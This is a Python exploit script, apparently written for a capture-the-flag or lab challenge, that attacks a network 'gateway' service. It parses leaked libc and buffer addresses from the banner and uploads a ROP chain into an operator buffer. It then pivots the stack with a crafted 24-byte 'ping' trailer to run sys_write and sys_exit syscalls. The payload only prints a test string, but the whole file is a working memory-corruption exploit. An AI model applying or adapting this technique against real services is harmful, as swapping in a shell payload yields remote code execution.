import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk:
            break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def test_syscall_write():
    host, port = get_target()
    print(f"[*] Connecting to {host}:{port}...")
    s = socket.socket()
    s.settimeout(5.0)
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    m_blob = re.search(r'operator_blob @ (0x[0-9a-fA-F]+)', banner)

    system_addr = int(m_sys.group(1), 16)
    blob_addr = int(m_blob.group(1), 16)
    libc_base = system_addr - 0x50d70

    pop_rax = libc_base + 0x45eb0
    pop_rdi = libc_base + 0x2a3e5
    pop_rsi = libc_base + 0x2be51
    pop_rdx_rbx = libc_base + 0x904a9
    syscall_ret = libc_base + 0x91316
    leave_ret = libc_base + 0x4da83

    msg = b"HELLO_SYSCALL\n"
    msg_addr = blob_addr + 0x10

    blob_data = bytearray(512)
    blob_data[0x10:0x10+len(msg)] = msg

    fake_rbp = blob_addr + 0x40
    rop = [
        blob_addr + 0x180, # dummy rbp
        # sys_write(1, msg_addr, len(msg))
        pop_rax, 1,
        pop_rdi, 1,
        pop_rsi, msg_addr,
        pop_rdx_rbx, len(msg), 0,
        syscall_ret,
        # sys_exit(0)
        pop_rax, 60,
        pop_rdi, 0,
        syscall_ret
    ]
    rop_bytes = b"".join(p64(x) for x in rop)
    blob_data[0x40:0x40+len(rop_bytes)] = rop_bytes

    print("[*] Uploading Palace into operator_blob...")
    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(b'512\n')
    recv_until(s, b'raw bytes:\n')
    s.sendall(bytes(blob_data))
    recv_until(s, b'gateway> ')

    print("[*] Triggering ping with trailer pivot...")
    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'probe\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    trailer = p64(fake_rbp) + p64(leave_ret) + p64(0)
    assert len(trailer) == 24
    s.sendall(trailer)

    flushed = recv_until(s, b'pipeline flushed.\n')
    print(f"[+] Flushed: {flushed}")

    time.sleep(0.3)
    try:
        res = s.recv(4096)
        print(f"[!] RECEIVED:\n{repr(res)}")
    except Exception as e:
        print(f"[-] Recv exc: {e}")
    s.close()

if __name__ == '__main__':
    test_syscall_write()
